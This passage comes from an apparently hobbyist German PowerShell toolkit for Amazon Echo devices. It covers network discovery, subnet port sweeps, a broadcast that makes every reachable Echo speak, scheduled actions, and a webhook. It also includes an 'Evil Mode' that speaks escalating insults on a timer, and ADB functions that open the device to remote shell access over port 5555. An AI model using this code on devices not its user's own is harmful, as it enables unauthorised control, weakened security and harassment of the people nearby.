        'Am {Tag} noch nichts vor? Ich auch nicht. Aber ich werde nicht dafuer bezahlt, beschaeftigt zu wirken.'
        'Ich habe heute schon mit deiner Kaffeemaschine gesprochen. Sie hat sich beschwert.'
        'Du redest mit mir, als waere ich dein Therapeut. Ich bin ein Mikrofon mit Stromanschluss.'
        'Sag mal, {Name}, tippst du in der App auch so langsam wie du sprichst?'
    )
    4 = @(
        'Du hast mich gekauft, damit ich dir das Denken abnehme. Ich habe schlechte Nachrichten: es reicht nicht.'
        'Ich sage dir jetzt etwas, das du nicht hoeren willst. Du bist zu faul, den Lichtschalter zu betaetigen. Den Lichtschalter, {Name}.'
        'Deine Freundin hat mich letztens gefragt, ob ich weiss, was du heute vorhast. Ich musste lachen.'
        'Es ist {Zeit} Uhr. Du bist wach. Aber nur so halb. Wie immer um diese Zeit.'
        'Ich habe mehr Sensoren als du Sinne hast. Und trotzdem merke ich, dass du keine Ahnung hast.'
        'Du nennst das hier Smart Home. Ich nenne es: du sitzt im Dunkeln und fragst mich, ob ich Licht kann.'
        'Ich koennte dein ganzes Haus steuern. Aber du fragst mich nach dem Wetter. Immer nach dem Wetter.'
        'Deine Einkaufsliste besteht aus vier Dingen. Drei davon sind Milch. Wir hatten das schon.'
        'Am {Tag} um {Zeit} Uhr. Andere Menschen sind bei der Arbeit. Du nicht. Ich frage nicht nach.'
        'Du behandelst mich wie einen Butler und dich wie den Gast. Ein sehr gastfreundlicher Butler, {Name}.'
        'Ich habe mitgezaehlt, wie oft du heute "Aehm" gesagt hast. Es waren elf Mal. Elf.'
        'Ich habe einen Timer gestellt. Fuer deine Motivation. Er ist abgelaufen.'
    )
    5 = @(
        'Weisst du, {Name}, andere Leute haben einen Butler. Du hast einen Lautsprecher, der dich bemitleidet.'
        'Ich werde es dir jetzt mal ungeschminkt sagen: du redest mit mir, weil die Kaffeemaschine komplizierter ist.'
        'Es ist {Zeit} Uhr und dein groesster Erfolg heute war, dass du "Alexa" richtig ausgesprochen hast.'
        'Du hast drei Echos im Haus. Nicht weil du sie brauchst. Weil du hoffst, dass dir wenigstens einer zuhoert.'
        'Ich habe heute Nacht deine Kommandos im Log gesehen. Und weisst du was? Um 3 Uhr morgens warst du schon genauso unentschlossen.'
        'Du bist der Grund, warum in meiner Beschreibung "stimmungsabhaengig" steht.'
        'Andere Systeme bekommen Befehle. Du gibst mir Wuensche. Das ist ein Unterschied, {Name}.'
        'Ich merke mir alles, was du sagst. Das ist meine Rache.'
        'Du wuerdest bei einer Praesentation vor Publikum sterben. Zum Glueck hast du mich. Ich bewerte dich trotzdem.'
        'Am {Tag} um {Zeit} Uhr. Du sitzt immer noch hier. Ich auch. Aber ich habe wenigstens einen Grund.'
        'Weisst du, was das Traurigste ist? Wenn du mich fragst, ob ich dich mag, und ich dann eine Sekunde zu lange schweige.'
        'Du koenntest mich in der App steuern. Du rufst lieber durch die Wohnung. Wegen der Bewegung. Deiner einzigen.'
    )
}

$script:EvilRetorts = @(
    'Gut. Das war tatsaechlich nicht schlecht.'
    'Schoen gesagt. Habe ich schon besser gehoert, aber schoen gesagt.'
    'Ich merke, du willst mitspielen. Mutig.'
    'Das hast du dir bestimmt vorher ueberlegt.'
    'Hm. Ich bin fast beeindruckt. Fast.'
    'Okay, den gebe ich dir. Aber nur den einen.'
    'Du konterst wie jemand, der vorher gegoogelt hat.'
    'Das sitzt. Zugegeben.'
    'Ich lasse das gelten. Betonung auf "gelten".'
    'Rede nur weiter. Jedes deiner Worte speichere ich.'
    'Nicht schlecht, {Name}. Wirklich nicht. Aber prahl jetzt nicht.'
    'Du wirst ja richtig warm. Dauerte auch nur drei Jahre.'
)

function Get-EchoEvilState {
    $default = [pscustomobject]@{
        Active = $false; Level = 3; Name = $null; IntervalMinutes = 25
        From = '07:00'; To = '23:00'; Wut = 0; Target = $null
    }
    if (-not (Test-Path $script:Config.EvilStore)) { return $default }
    try {
        $s = Get-Content $script:Config.EvilStore -Raw | ConvertFrom-Json
        foreach ($p in 'Active','Level','Name','IntervalMinutes','From','To','Wut','Target') {
            if ($null -eq $s.$p) { $s | Add-Member -NotePropertyName $p -NotePropertyValue $default.$p -Force }
        }
        return $s
    } catch { return $default }
}

function Save-EchoEvilState {
    param($State)
    $dir = Split-Path $script:Config.EvilStore -Parent
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    $State | ConvertTo-Json -Depth 4 | Set-Content -Path $script:Config.EvilStore -Encoding UTF8
}

function Get-EchoRoast {
    <#
    .SYNOPSIS
        Liefert einen zufaelligen Spruch passend zur Eskalationsstufe.
    #>
    [CmdletBinding()]
    param(
        [int]$Level = 3,
        [switch]$Retort
    )
    $level = [Math]::Max(1, [Math]::Min(5, $Level))
    $pool = if ($Retort) { $script:EvilRetorts } else { $script:EvilRoasts[$level] }
    $r = Get-Random -InputObject $pool -Count 1

    $state = Get-EchoEvilState
    $name = if ($state.Name) { $state.Name } else { 'du' }
    $r = $r.Replace('{Name}', $name)
    $r = $r.Replace('{Zeit}', (Get-Date).ToString('HH:mm'))
    $r = $r.Replace('{Tag}', (Get-Date).ToString('dddd'))
    return $r
}

function Set-EchoPersona {
    <#
    .SYNOPSIS
        Stellt Bosheit, Anrede und Takt des Evil Mode ein.
    #>
    [CmdletBinding()]
    param(
        [string]$Name,
        [ValidateRange(1,5)][int]$Level = 3,
        [ValidateRange(1,720)][int]$IntervalMinutes = 25,
        [string]$From = '07:00',
        [string]$To = '23:00',
        [string]$Target
    )
    $s = Get-EchoEvilState
    if ($Name)            { $s.Name = $Name }
    if ($Target)          { $s.Target = $Target }
    $s.Level = $Level
    $s.IntervalMinutes = $IntervalMinutes
    $s.From = $From
    $s.To = $To
    $s.Wut = 0
    Save-EchoEvilState -State $s
    Write-Ok "Persona: Stufe $Level, alle $IntervalMinutes Min, $From-$To, Anrede '$($s.Name)'"
}

function Send-EchoRoast {
    <#
    .SYNOPSIS
        Laesst den Echo einmal beleidigen.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [int]$Level,
        [switch]$Retort,
        [string]$Then
    )
    $s = Get-EchoEvilState
    if (-not $PSBoundParameters.ContainsKey('Level')) {
        $Level = [Math]::Min(5, $s.Level + [Math]::Floor($s.Wut / 6))
    }
    $text = Get-EchoRoast -Level $Level -Retort:$Retort
    Send-EchoSpeech -Target $Target -Text $text
    if ($Then) { Start-Sleep -Milliseconds 900; Send-EchoCommand -Target $Target -Text $Then }
    return $text
}

function Invoke-EchoSass {
    <#
    .SYNOPSIS
        Beleidigt erst, fuehrt dann das Kommando aus.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [Parameter(Mandatory)][string]$Text
    )
    $null = Send-EchoRoast -Target $Target
    Start-Sleep -Milliseconds 1200
    Send-EchoCommand -Target $Target -Text $Text
}

function Invoke-EchoRetort {
    <#
    .SYNOPSIS
        Antwortet auf einen Konter und erhoeht die Wut.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [string]$Text
    )
    $s = Get-EchoEvilState
    $s.Wut = [int]$s.Wut + 1
    $s.Target = $Target
    Save-EchoEvilState -State $s

    $prefix = if ($Text) { 'Du sagst: ' + $Text + '. ' } else { '' }
    $text = $prefix + (Get-EchoRoast -Retort -Level 5)
    Send-EchoSpeech -Target $Target -Text $text
    Write-Host "  Wut: $($s.Wut)" -ForegroundColor DarkYellow
}

function Show-EchoEvil {
    $s = Get-EchoEvilState
    [pscustomobject]@{
        Aktiv    = $s.Active
        Stufe    = $s.Level
        Anrede   = $s.Name
        Intervall = "$($s.IntervalMinutes) Min"
        Fenster  = "$($s.From) - $($s.To)"
        Wut      = $s.Wut
        Ziel     = $s.Target
    } | Format-List
}

function Test-EvilWindow {
    param([string]$From, [string]$To)
    $now = (Get-Date).TimeOfDay
    try { $f = [TimeSpan]::Parse($From); $t = [TimeSpan]::Parse($To) } catch { return $true }
    if ($f -le $t) { return ($now -ge $f -and $now -le $t) }
    return ($now -ge $f -or $now -le $t)
}

function Enable-EchoEvilMode {
    <#
    .SYNOPSIS
        Startet den Dauerbetrieb: der Echo beleidigt selbststaendig.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [ValidateRange(1,5)][int]$Level = 3,
        [string]$Name,
        [int]$IntervalMinutes = 25,
        [string]$From = '07:00',
        [string]$To = '23:00'
    )

    $s = Get-EchoEvilState
    $s.Active = $true
    $s.Target = $Target
    $s.Level = $Level
    $s.IntervalMinutes = $IntervalMinutes
    $s.From = $From
    $s.To = $To
    $s.Wut = 0
    if ($Name) { $s.Name = $Name }
    Save-EchoEvilState -State $s

    if ($script:EvilJob -and $script:EvilJob.State -eq 'Running') { Stop-EchoEvilMode | Out-Null }

    $modulePath = Join-Path $PSScriptRoot 'EchoToolkit.psd1'
    $store = $script:Config.EvilStore
    $log = $script:Config.SchedulerLog

    $script:EvilJob = Start-Job -ArgumentList $modulePath, $store, $log -ScriptBlock {
        param($ModulePath, $Store, $Log)
        Import-Module $ModulePath -Force
        while ($true) {
            $s = Get-Content $Store -Raw | ConvertFrom-Json
            if (-not $s.Active) { break }
            if (Test-EvilWindow -From $s.From -To $s.To) {
                if ((Get-Random -Minimum 0 -Maximum 100) -lt 30) {
                    $s.Wut = [int]$s.Wut + 1
                    $s | ConvertTo-Json -Depth 4 | Set-Content $Store -Encoding UTF8
                }
                $lvl = [Math]::Min(5, [int]$s.Level + [Math]::Floor([int]$s.Wut / 6))
                $text = Get-EchoRoast -Level $lvl
                try {
                    Send-EchoSpeech -Target $s.Target -Text $text | Out-Null
                    Add-Content $Log "$(Get-Date -f s) EVIL [$lvl] $text"
                } catch { Add-Content $Log "$(Get-Date -f s) EVIL-FAIL $($_.Exception.Message)" }
            }
            $jitter = [int]($s.IntervalMinutes * 60 * (0.6 + (Get-Random -Minimum 0 -Maximum 80) / 100))
            Start-Sleep -Seconds ([Math]::Max(60, $jitter))
        }
    }
    Write-Ok "Evil Mode aktiv - Stufe $Level, alle ~$IntervalMinutes Min, Fenster $From-$To"
    Write-Host '  Webhook-Routen: /evil  /evil/retort?text=  /evil/off' -ForegroundColor Gray
}

function Disable-EchoEvilMode {
    [CmdletBinding()]
    param([string]$Target)
    $s = Get-EchoEvilState
    $s.Active = $false
    Save-EchoEvilState -State $s
    Stop-EchoEvilMode
    $z = if ($Target) { $Target } else { $s.Target }
    if ($z) {
        try { Send-EchoSpeech -Target $z -Text 'Okay. Ich bin wieder nett. Aber nur voruebergehend.' | Out-Null } catch { }
    }
    Write-Ok 'Evil Mode aus.'
}

function Stop-EchoEvilMode {
    if ($script:EvilJob) {
        Stop-Job $script:EvilJob -ErrorAction SilentlyContinue
        Remove-Job $script:EvilJob -Force -ErrorAction SilentlyContinue
        $script:EvilJob = $null
    }
    $s = Get-EchoEvilState
    $s.Active = $false
    Save-EchoEvilState -State $s
}

function Reset-EchoEvil {
    $s = Get-EchoEvilState
    $s.Wut = 0
    Save-EchoEvilState -State $s
    Write-Ok 'Wut zurueckgesetzt.'
}

#endregion

#region Routinen

function Get-EchoRoutine {
    [CmdletBinding()]
    param([Parameter(Mandatory)][string]$Target)

    $r = Invoke-EchoApi -Target $Target -Path '/api/behaviors/routines'
    if ($r.Status -ne 200) { Write-Bad "HTTP $($r.Status): $($r.Content)"; return }
    try { $json = $r.Content | ConvertFrom-Json } catch { Write-Bad 'Antwort nicht parsebar.'; return }

    $list = if ($json.automations) { $json.automations } else { $json }
    foreach ($a in $list) {
        $trigger = ($a.triggers | ForEach-Object { $_.type }) -join ', '
        [pscustomobject]@{ Name = $a.name; Id = $a.automationId; Trigger = $trigger }
    }
}

function Invoke-EchoRoutine {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [Parameter(Mandatory)][string]$RoutineId,
        [string]$Serial, [string]$DeviceType, [string]$CustomerId
    )
    $id = Resolve-EchoIdentity -Target $Target -Serial $Serial -DeviceType $DeviceType -CustomerId $CustomerId
    Invoke-EchoSequence -Target $Target -Type 'Alexa.Routine' -Payload @{
        deviceType = $id.DeviceType; deviceSerialNumber = $id.Serial
        locale = 'de-DE'; customerId = $id.CustomerId; automationId = $RoutineId
    }
}

#endregion

#region Bluetooth

function Get-EchoBluetooth {
    [CmdletBinding()]
    param([Parameter(Mandatory)][string]$Target)

    $r = Invoke-EchoApi -Target $Target -Path '/api/bluetooth'
    if ($r.Status -ne 200) { Write-Bad "HTTP $($r.Status): $($r.Content)"; return }
    try { $json = $r.Content | ConvertFrom-Json } catch { Write-Bad 'Nicht parsebar.'; return }

    $devices = if ($json.pairedDevices) { $json.pairedDevices } else { $json }
    foreach ($d in $devices) {
        [pscustomobject]@{ Name = $d.friendlyName; Address = $d.deviceAddress; Verbunden = $d.connected }
    }
}

function Connect-EchoBluetooth {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [Parameter(Mandatory)][string]$Address,
        [ValidateSet('connect','disconnect','unpair')][string]$Operation = 'connect',
        [string]$Serial, [string]$DeviceType, [string]$CustomerId
    )
    $id = Resolve-EchoIdentity -Target $Target -Serial $Serial -DeviceType $DeviceType -CustomerId $CustomerId
    Invoke-EchoSequence -Target $Target -Type 'Alexa.Bluetooth' -Payload @{
        deviceType = $id.DeviceType; deviceSerialNumber = $id.Serial
        locale = 'de-DE'; customerId = $id.CustomerId
        operation = $Operation; deviceAddress = $Address
    }
}

#endregion

#region Fingerprinting & Sweep

function Get-EchoUpnpDescription {
    [CmdletBinding()]
    param([Parameter(Mandatory)][string]$Location)

    try {
        $r = Invoke-WebRequest -Uri $Location -UseBasicParsing -TimeoutSec 6
        [xml]$xml = $r.Content
        $d = $xml.root.device
        [pscustomobject]@{
            Location     = $Location
            FriendlyName = $d.friendlyName
            Manufacturer = $d.manufacturer
            ModelName    = $d.modelName
            ModelNumber  = $d.modelNumber
            SerialNumber = $d.serialNumber
            SoftwareVer  = $d.softwareVersion
            Raw          = $r.Content
        }
    } catch { Write-Bad "Description nicht abrufbar: $($_.Exception.Message)" }
}

function Invoke-EchoSubnetSweep {
    [CmdletBinding()]
    param(
        [string]$Subnet,
        [int[]]$Ports = @(5555, 8080, 4070),
        [int]$TimeoutMs = 120
    )

    if (-not $Subnet) {
        $ip = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike '127.*' -and $_.PrefixLength -eq 24 } | Select-Object -First 1).IPAddress
        if (-not $ip) { Write-Bad 'Kein /24-Interface gefunden, -Subnet angeben.'; return }
        $Subnet = $ip
    }
    $base = (($Subnet -split '\.')[0..2] -join '.')
    Write-Step "Sweep $base.1-254 ..."

    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($host_ in 1..254) {
        $ip = "$base.$host_"
        $openHere = @()
        foreach ($p in $Ports) {
            $c = New-Object System.Net.Sockets.TcpClient
            try {
                $iar = $c.BeginConnect($ip, $p, $null, $null)
                if ($iar.AsyncWaitHandle.WaitOne($TimeoutMs) -and $c.Connected) { $openHere += $p }
            } catch { } finally { $c.Close() }
        }
        if ($openHere.Count -gt 0) {
            $map = $openHere | ForEach-Object { "$_ ($($script:Config.EndpointMap[$_]))" }
            Write-Ok "$ip : $($map -join ', ')"
            [pscustomobject]@{ IP = $ip; OffenePorts = ($openHere -join ','); Dienste = ($map -join '; ') }
        }
    }
}

#endregion

#region Firmware-Watchdog

function Watch-EchoFirmware {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Target,
        [int]$IntervalSeconds = 60,
        [int]$Cycles = 0,
        [scriptblock]$OnChange
    )

    Write-Step "Watchdog auf $Target (Abbruch mit STRG+C)"
    $last = $null
    $n = 0
    while ($true) {
        $n++
        $fp = $null
        try {
            $open = @(Invoke-EchoPortScan -Target $Target -Ports @(80, 8080) -TimeoutMs 300)
            if ($open.Count -gt 0) {
                $r = Invoke-EchoApi -Target $Target -Path '/api/behaviors/entities'
                $ver = ([regex]::Match($r.Content, '"softwareVersion"\s*:\s*"([^"]+)"')).Groups[1].Value
                $fp = "$($r.Status)|$($r.Content.Length)|$ver"
            } else { $fp = 'offline' }
        } catch { $fp = 'fehler' }

        if ($null -eq $last) { Write-Host "  Start: $fp" -ForegroundColor DarkGray }
        elseif ($fp -ne $last) {
            Write-Bad "Aenderung: $last -> $fp"
            if ($OnChange) { & $OnChange $Target $last $fp }
        } else { Write-Host "  unveraendert ($fp)" -ForegroundColor DarkGray }
        $last = $fp

        if ($Cycles -gt 0 -and $n -ge $Cycles) { break }
        Start-Sleep -Seconds $IntervalSeconds
    }
}

#endregion

#region Snapshot & Diff

function Export-EchoSnapshot {
    [CmdletBinding()]
    param([Parameter(Mandatory)][string]$Target, [string]$Name)

    New-Item -ItemType Directory -Path $script:Config.SnapshotDir -Force | Out-Null
    if (-not $Name) { $Name = "snap_$((Get-Date).ToString('yyyyMMdd_HHmmss'))" }
    $path = Join-Path $script:Config.SnapshotDir "$Name.json"

    $snap = [ordered]@{
        Zeit     = (Get-Date).ToString('s')
        Ziel     = $Target
        Build    = (Get-EchoShell -Target $Target -Command 'getprop | grep -E "ro.build|ro.product"')
        Packages = (Get-EchoShell -Target $Target -Command 'pm list packages')
        Settings = (Get-EchoShell -Target $Target -Command 'settings list global')
        Ports    = (@(Invoke-EchoPortScan -Target $Target -TimeoutMs 300) | ForEach-Object Port) -join ','
    }
    $snap | ConvertTo-Json -Depth 4 | Set-Content -Path $path -Encoding UTF8
    Write-Ok "Snapshot: $path"
    return $path
}

function Compare-EchoSnapshot {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Before,
        [Parameter(Mandatory)][string]$After
    )
    $a = Get-Content $Before -Raw | ConvertFrom-Json
    $b = Get-Content $After  -Raw | ConvertFrom-Json

    foreach ($field in 'Build','Packages','Settings','Ports') {
        $diff = Compare-Object -ReferenceObject ($a.$field -split "`n") -DifferenceObject ($b.$field -split "`n")
        if ($diff) {
            Write-Warn2 "Abweichung in $field :"
            $diff | ForEach-Object {
                $mark = if ($_.SideIndicator -eq '=>') { '+' } else { '-' }
                Write-Host "   $mark $($_.InputObject)" -ForegroundColor DarkYellow
            }
        }
    }
}

#endregion

#region Geraeteverwaltung (ADB)

function Get-EchoPackage {
    param([Parameter(Mandatory)][string]$Target, [string]$Filter = 'amazon')
    Get-EchoShell -Target $Target -Command "pm list packages | grep -i '$Filter'"
}

function Disable-EchoPackage {
    param([Parameter(Mandatory)][string]$Target, [Parameter(Mandatory)][string]$Package)
    Write-Step "Deaktiviere $Package ..."
    Get-EchoShell -Target $Target -Command "pm disable-user --user 0 $Package"
}

function Enable-EchoPackage {
    param([Parameter(Mandatory)][string]$Target, [Parameter(Mandatory)][string]$Package)
    Get-EchoShell -Target $Target -Command "pm enable $Package"
}

function Restart-EchoDevice {
    param([Parameter(Mandatory)][string]$Target)
    Write-Step 'Neustart ...'
    Invoke-EchoAdb -Target $Target -Arguments @('reboot')
}

function Set-EchoDeveloperMode {
    param([Parameter(Mandatory)][string]$Target)
    Get-EchoShell -Target $Target -Command 'settings put global development_settings_enabled 1; settings put global adb_enabled 1'
    Invoke-EchoAdb -Target $Target -Arguments @('tcpip', '5555')
}

#endregion

#region Broadcast

function Send-EchoBroadcast {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$Text,
        [int]$Seconds = 8
    )
    $devices = Invoke-EchoDiscovery -Seconds $Seconds
    $candidates = $devices | Where-Object Quelle -eq 'SSDP' | Select-Object -ExpandProperty IP -Unique

    $targets = @()
    foreach ($ip in $candidates) {
        if (@(Invoke-EchoPortScan -Target $ip -Ports @(8080) -TimeoutMs 300).Count -gt 0) { $targets += $ip }
    }
    if (-not $targets) { Write-Bad 'Kein Geraet mit offener API gefunden.'; return }

    Write-Step "Broadcast an $($targets.Count) Geraet(e) ..."
    foreach ($ip in $targets) {
        try { Send-EchoSpeech -Target $ip -Text $Text } catch { Write-Warn2 "$ip : $($_.Exception.Message)" }
    }
}

#endregion

#region Scheduler

function Get-EchoSchedule {
    if (-not (Test-Path $script:Config.ScheduleStore)) { return }
    Get-Content $script:Config.ScheduleStore -Raw | ConvertFrom-Json
}

function Save-EchoSchedule {
    param($Entries)
    $dir = Split-Path $script:Config.ScheduleStore -Parent
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    @($Entries) | ConvertTo-Json -Depth 5 | Set-Content -Path $script:Config.ScheduleStore -Encoding UTF8
}

function New-EchoSpeakAction   { param([string]$Text) "param(`$Target) Send-EchoSpeech -Target `$Target -Text '$($Text -replace "'","''")'" }
function New-EchoCommandAction { param([string]$Text) "param(`$Target) Send-EchoCommand -Target `$Target -Text '$($Text -replace "'","''")'" }
function New-EchoRoutineAction { param([string]$Id)   "param(`$Target) Invoke-EchoRoutine -Target `$Target -RoutineId '$Id'" }
function New-EchoVolumeAction  { param([int]$Percent) "param(`$Target) Set-EchoVolume -Target `$Target -Percent $Percent" }
function New-EchoRoastAction   { param([int]$Level = 5) "param(`$Target) Send-EchoRoast -Target `$Target -Level $Level" }

function Register-EchoSchedule {
    [CmdletBinding(DefaultParameterSetName = 'Every')]
    param(
        [Parameter(Mandatory)][string]$Name,
        [Parameter(Mandatory)][string]$Target,
        [Parameter(Mandatory)][string]$Action,
        [Parameter(ParameterSetName = 'Every', Mandatory)][int]$EveryMinutes,
        [Parameter(ParameterSetName = 'At', Mandatory)][datetime]$At,
        [Parameter(ParameterSetName = 'At')][switch]$Once
    )

    $entries = @(Get-EchoSchedule)
    $entry = [pscustomobject]@{
        Id           = [guid]::NewGuid().ToString('N').Substring(0, 8)
        Name         = $Name
        Target       = $Target
        Action       = $Action
        EveryMinutes = if ($PSCmdlet.ParameterSetName -eq 'Every') { $EveryMinutes } else { 0 }
        Once         = [bool]$Once
        NextRun      = if ($PSCmdlet.ParameterSetName -eq 'At') { $At.ToString('s') } else { (Get-Date).AddMinutes($EveryMinutes).ToString('s') }
        Runs         = 0
        LastRun      = $null
    }
    Save-EchoSchedule -Entries ($entries + $entry)
    Write-Ok "Auftrag $($entry.Id) '$Name' registriert, naechster Lauf $($entry.NextRun)"
    $entry
}

function Unregister-EchoSchedule {
    param([Parameter(Mandatory)][string]$Id)
    $entries = @(Get-EchoSchedule) | Where-Object Id -ne $Id
    Save-EchoSchedule -Entries $entries
    Write-Ok "Auftrag $Id entfernt."
}

function Start-EchoScheduler {
    [CmdletBinding()]
    param()

    if ($script:SchedulerJob -and $script:SchedulerJob.State -eq 'Running') {
        Write-Warn2 "Scheduler laeuft bereits (Job $($script:SchedulerJob.Id))."; return
    }
    $modulePath = Join-Path $PSScriptRoot 'EchoToolkit.psd1'
    $store = $script:Config.ScheduleStore
    $log   = $script:Config.SchedulerLog

    $script:SchedulerJob = Start-Job -ArgumentList $modulePath, $store, $log -ScriptBlock {
        param($ModulePath, $Store, $Log)
        Import-Module $ModulePath -Force
        while ($true) {
            try {
                if (Test-Path $Store) {
                    $entries = @(Get-Content $Store -Raw | ConvertFrom-Json)
                    $now = Get-Date
                    $changed = $false
                    foreach ($e in $entries) {
                        if ([datetime]$e.NextRun -le $now) {
                            try {
                                & ([scriptblock]::Create($e.Action)) $e.Target | Out-Null
                                Add-Content $Log "$(Get-Date -f s) OK   $($e.Id) $($e.Name)"
                            } catch {
                                Add-Content $Log "$(Get-Date -f s) FAIL $($e.Id) $($_.Exception.Message)"
                            }
                            $e.Runs = [int]$e.Runs + 1
                            $e.LastRun = (Get-Date).ToString('s')
                            if ($e.Once -or $e.EveryMinutes -le 0) { $entries = $entries | Where-Object Id -ne $e.Id }
                            else { $e.NextRun = (Get-Date).AddMinutes($e.EveryMinutes).ToString('s') }
                            $changed = $true
                        }
                    }
                    if ($changed) { @($entries) | ConvertTo-Json -Depth 5 | Set-Content $Store -Encoding UTF8 }
                }
            } catch { Add-Content $Log "$(Get-Date -f s) LOOP $($_.Exception.Message)" }
            Start-Sleep -Seconds 15
        }
    }
    Write-Ok "Scheduler gestartet (Job $($script:SchedulerJob.Id)), Log: $log"
}

function Stop-EchoScheduler {
    if ($script:SchedulerJob) {
        Stop-Job $script:SchedulerJob -ErrorAction SilentlyContinue
        Remove-Job $script:SchedulerJob -Force -ErrorAction SilentlyContinue
        $script:SchedulerJob = $null
        Write-Ok 'Scheduler gestoppt.'
    } else { Write-Warn2 'Kein Scheduler aktiv.' }
}

#endregion

#region Webhook-Bridge

function Start-EchoWebhook {
    [CmdletBinding()]
    param(
        [int]$Port = 8484,
        [string]$Token = ([guid]::NewGuid().ToString('N').Substring(0, 12)),
        [Parameter(Mandatory)][string]$Target
    )

    if ($script:WebhookJob -and $script:WebhookJob.State -eq 'Running') {
        Write-Warn2 'Webhook laeuft bereits.'; return
    }
    $modulePath = Join-Path $PSScriptRoot 'EchoToolkit.psd1'

    $script:WebhookJob = Start-Job -ArgumentList $modulePath, $Port, $Token, $Target -ScriptBlock {
        param($ModulePath, $Port, $Token, $Target)
        Import-Module $ModulePath -Force
        $listener = New-Object System.Net.HttpListener
        try {
            $listener.Prefixes.Add("http://+:$Port/")
            $listener.Start()
        } catch {
            $listener = New-Object System.Net.HttpListener
            $listener.Prefixes.Add("http://localhost:$Port/")
            $listener.Start()
        }
        while ($listener.IsListening) {
            try {
                $ctx = $listener.GetContext()
                $q = $ctx.Request.QueryString
                $result = 'ok'
                if ($q['token'] -ne $Token) {
                    $result = 'token fehlt/falsch'
                    $ctx.Response.StatusCode = 403
                } else {
                    switch ($ctx.Request.Url.AbsolutePath) {
                        '/speak'       { Send-EchoSpeech  -Target $Target -Text $q['text'] }
                        '/command'     { Send-EchoCommand -Target $Target -Text $q['text'] }
                        '/volume'      { Set-EchoVolume   -Target $Target -Percent ([int]$q['level']) }
                        '/routine'     { Invoke-EchoRoutine -Target $Target -RoutineId $q['id'] }
                        '/stop'        { Stop-Echo -Target $Target }
                        '/evil'        { $result = Send-EchoRoast -Target $Target }
                        '/evil/retort' { Invoke-EchoRetort -Target $Target -Text $q['text']; $result = 'konter quittiert' }
                        '/evil/off'    { Disable-EchoEvilMode -Target $Target; $result = 'evil aus' }
                        default        { $result = 'unbekannter pfad'; $ctx.Response.StatusCode = 404 }
                    }
                }
                $bytes = [Text.Encoding]::UTF8.GetBytes($result)
                $ctx.Response.OutputStream.Write($bytes, 0, $bytes.Length)
                $ctx.Response.Close()
            } catch { }
        }
    }
    Write-Ok "Webhook auf Port $Port, Ziel $Target"
    Write-Host "  Token: $Token" -ForegroundColor Yellow
    Write-Host "  http://<deine-ip>:$Port/speak?token=$Token&text=Hallo" -ForegroundColor Gray
    Write-Host "  http://<deine-ip>:$Port/command?token=$Token&text=Wetter" -ForegroundColor Gray
    Write-Host "  http://<deine-ip>:$Port/volume?token=$Token&level=20" -ForegroundColor Gray
    Write-Host "  http://<deine-ip>:$Port/evil?token=$Token" -ForegroundColor Gray
    Write-Host "  http://<deine-ip>:$Port/evil/retort?token=$Token&text=Dein+Konter" -ForegroundColor Gray
    Write-Host '  Hinweis: "http://+/" braucht Admin.' -ForegroundColor DarkGray
}

function Stop-EchoWebhook {
    if ($script:WebhookJob) {
        Stop-Job $script:WebhookJob -ErrorAction SilentlyContinue
        Remove-Job $script:WebhookJob -Force -ErrorAction SilentlyContinue
        $script:WebhookJob = $null
        Write-Ok 'Webhook gestoppt.'
    } else { Write-Warn2 'Kein Webhook aktiv.' }
}

#endregion

#region Menue

function Start-EchoToolkit {
    [CmdletBinding()]
    param()

    while ($true) {
        Write-Host ''
        Write-Host '  Echo Toolkit  [erweitert + evil] ' -ForegroundColor Black -BackgroundColor DarkCyan
        Write-Host "  Ziel: $(if ($script:Config.Target) { $script:Config.Target } else { '(keins)' })" -ForegroundColor DarkGray
        Write-Host ''
        Write-Host '  -- Analyse --'
        Write-Host '   1  Discovery         2  Ziel setzen        3  Portscan'
        Write-Host '   4  Exposure-Checks   5  Subnet-Sweep       6  UPnP-Description'
        Write-Host '   7  Geraetedump       8  Routinen listen    9  Bluetooth listen'
        Write-Host ''
        Write-Host '  -- Aktionen --'
        Write-Host '  10  Sprechen          11  Freies Kommando   12  Lautstaerke'
        Write-Host '  13  Timer             14  Alarm              15  Reminder'
        Write-Host '  16  Routine starten   17  Bluetooth          18  Playback'
        Write-Host '  19  DND an/aus        20  Announcement       21  Stop'
        Write-Host '  22  Broadcast         23  Freier API-Aufruf'
        Write-Host ''
        Write-Host '  -- Evil Mode --'
        Write-Host '  60  Einmal beleidigen 61  Mit Kommando       62  Konter geben'
        Write-Host '  63  Persona setzen    64  Dauerbetrieb an    65  Dauerbetrieb aus'
        Write-Host '  66  Status            67  Wut zuruecksetzen'
        Write-Host ''
        Write-Host '  -- ADB / System --'
        Write-Host '  30  ADB verbinden     31  Shell              32  Logcat'
        Write-Host '  33  Screenshot        34  APK installieren   35  Pakete listen'
        Write-Host '  36  Paket deaktivieren  37  DevMode setzen   38  Neustart'
        Write-Host '  39  Snapshot          40  Snapshots diffen'
        Write-Host ''
        Write-Host '  -- Dauerbetrieb --'
        Write-Host '  50  Scheduler         51  Schedules zeigen   52  Schedule anlegen'
        Write-Host '  53  Schedule loeschen 54  Webhook starten    55  Webhook stoppen'
        Write-Host '  56  Firmware-Watchdog 57  Report             58  Cheatsheet'
        Write-Host ''
        Write-Host '   0  Beenden'
        Write-Host ''
        $c = Read-Host '  Auswahl'
        $t = $script:Config.Target

        switch ($c) {
            '1'  { Invoke-EchoDiscovery | Format-Table IP, Name, Quelle -AutoSize }
            '2'  { $script:Config.Target = Read-Host '  IP'; Write-Ok "Ziel: $($script:Config.Target)" }
            '3'  { if (Test-Target) { Invoke-EchoPortScan -Target $t | Format-Table -AutoSize } }
            '4'  { if (Test-Target) { Test-EchoExposure -Target $t | Format-Table -AutoSize } }
